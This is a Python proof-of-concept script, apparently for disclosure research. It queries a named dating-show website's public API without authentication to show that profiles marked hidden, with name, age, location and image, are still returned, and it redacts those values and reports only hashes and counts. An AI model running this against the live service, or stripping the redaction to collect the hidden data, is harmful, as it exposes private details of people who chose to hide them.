#!/usr/bin/env python3
"""Reproduce the hidden Dating profile disclosure without printing personal values."""

import argparse
import hashlib
import json
import sys
import urllib.error
import urllib.request
from datetime import datetime, timezone

ENDPOINT = "https://www.be-salt.com/api/getDatingContent"
REQUIRED_HIDDEN_FIELDS = {"name", "age", "location", "season", "episode", "image", "hide"}


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def sha256(value):
    return hashlib.sha256(value).hexdigest()


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--season", type=int, default=8, help="Season number to inspect (default: 8)")
    parser.add_argument("--output", help="Optional path for the redacted JSON result")
    parser.add_argument(
        "--expect-sha256",
        help="Fail if the response body hash differs from this value",
    )
    args = parser.parse_args()

    request = urllib.request.Request(
        ENDPOINT,
        headers={
            "Accept": "application/json",
            "User-Agent": "BeSalt-Security-Research-PoC/1.0",
        },
        method="GET",
    )
    opener = urllib.request.build_opener(NoRedirect)

    try:
        with opener.open(request, timeout=30) as response:
            status = response.status
            final_url = response.geturl()
            content_type = response.headers.get("Content-Type", "")
            body = response.read()
    except urllib.error.HTTPError as exc:
        print(f"HTTP error: {exc.code}; no response body was printed", file=sys.stderr)
        return 1
    except urllib.error.URLError as exc:
        print(f"Request failed: {exc.reason}", file=sys.stderr)
        return 1

    if final_url != ENDPOINT:
        print("Refusing a response whose final URL is not the exact scoped endpoint", file=sys.stderr)
        return 1

    body_hash = sha256(body)
    if args.expect_sha256 and body_hash != args.expect_sha256:
        print(f"Response hash mismatch: {body_hash}", file=sys.stderr)
        return 1

    try:
        payload = json.loads(body)
    except (UnicodeDecodeError, json.JSONDecodeError):
        print("Response was not valid JSON; no response body was printed", file=sys.stderr)
        return 1

    seasons = payload.get("seasons")
    if not isinstance(seasons, list):
        print("Response has no seasons array", file=sys.stderr)
        return 1

    selected = []
    for season in seasons:
        if not isinstance(season, list):
            continue
        selected.extend(record for record in season if record.get("season") == args.season)

    hidden = [record for record in selected if record.get("hide") is True]
    visible_by_api_flag = [record for record in selected if record.get("hide") is not True]

    redacted_hidden = []
    for record in hidden:
        identifier = record.get("image") or record.get("name")
        redacted_hidden.append(
            {
                "identifier_sha256": sha256(str(identifier).encode("utf-8")),
                "fields_and_types": {
                    key: type(value).__name__
                    for key, value in record.items()
                    if key in REQUIRED_HIDDEN_FIELDS
                },
                "name": "[redacted]",
                "location": "[redacted]",
                "image": "[redacted]",
                "age": f"[redacted {type(record.get('age')).__name__}]",
                "season": record.get("season"),
                "episode": f"[redacted {type(record.get('episode')).__name__}]",
                "hide": record.get("hide"),
            }
        )

    result = {
        "observed_at_utc": datetime.now(timezone.utc).isoformat(),
        "request": {
            "method": "GET",
            "url": ENDPOINT,
            "authentication": "none",
            "cookies": "none",
        },
        "response": {
            "status": status,
            "final_url": final_url,
            "content_type": content_type,
            "bytes": len(body),
            "sha256": body_hash,
            "top_level_keys": sorted(payload.keys()),
            "season_count": len(seasons),
        },
        "season": args.season,
        "api_record_count": len(selected),
        "api_records_with_hide_true": len(hidden),
        "api_records_not_marked_hidden": len(visible_by_api_flag),
        "hidden_records_redacted": redacted_hidden,
        "personal_values_printed": False,
    }

    rendered = json.dumps(result, ensure_ascii=False, indent=2) + "\n"
    if args.output:
        with open(args.output, "w", encoding="utf-8") as handle:
            handle.write(rendered)
    sys.stdout.write(rendered)

    if not selected or not hidden:
        print("No hidden record was observed for the selected season", file=sys.stderr)
        return 2
    missing = REQUIRED_HIDDEN_FIELDS.difference(hidden[0])
    if missing:
        print(f"Hidden record is missing expected fields: {sorted(missing)}", file=sys.stderr)
        return 2
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
